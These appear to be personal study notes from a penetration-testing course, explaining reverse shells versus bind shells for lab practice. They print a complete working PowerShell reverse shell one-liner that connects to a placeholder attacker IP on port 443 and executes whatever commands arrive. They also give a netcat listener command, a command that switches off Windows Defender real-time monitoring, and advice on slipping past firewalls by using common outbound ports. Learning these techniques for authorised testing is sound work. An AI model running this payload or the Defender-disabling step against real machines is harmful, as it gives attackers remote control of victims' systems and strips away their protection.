## Section 5: Reverse Shells (Super Easy Notes)

### 1. What is a Reverse Shell?
* In a **Reverse Shell**, **your Kali machine waits (listens)**, and the **victim machine connects back to you**.
* **Who is who?**
  * **Attacker (Kali) = Server** (starts a listener).
  * **Target (Victim) = Client** (connects to the attacker).

---

### 2. Why is a Reverse Shell Better Than a Bind Shell?
* Firewalls block unknown connections **coming inside** the network (so Bind Shells usually fail).
* Firewalls normally allow connections **going outside** to the internet on common ports like **`443` (HTTPS)**, **`80` (HTTP)**, or **`53` (DNS)**.
* So, when the victim connects **out** to our port `443`, the firewall thinks it is just normal website traffic.

---

### 3. Windows PowerShell Reverse Shell (Step-by-Step)
Windows does not have `nc.exe` installed by default. So we use **PowerShell**, which is already built into Windows.

#### Step 1: Start Listener on Attacker (Kali)
Run this on your Kali terminal to wait for the connection on port `443`:
```bash
sudo nc -lvnp 443
```
*(Note: We use `sudo` because port `443` is below `1024`.)*

#### Step 2: Run Payload on Target (Windows)
Run this command on the Windows victim (replace `<KALI_IP>` with your `tun0` IP):
```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('<KALI_IP>',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
* **`-nop`**: Starts PowerShell fast without loading user settings.
* **`-c`**: Runs the command inside the quotes.
* **`TCPClient('<KALI_IP>',443)`**: Connects back to your Kali IP on port `443`.

---

### 4. Antivirus & Firewall Notes
* **Windows Defender Block:** Windows Antivirus usually detects and blocks this raw PowerShell command (`ScriptContainedMaliciousContent`).
* **Turn Off Defender (For Lab Practice Only — Admin PowerShell):**
  ```powershell
  Set-MpPreference -DisableRealtimeMonitoring $true
  ```
* **Smart Firewalls (DPI):** Advanced firewalls check the *inside* of network packets (Deep Packet Inspection). They can still spot and block unencrypted reverse shells even on port `443`.
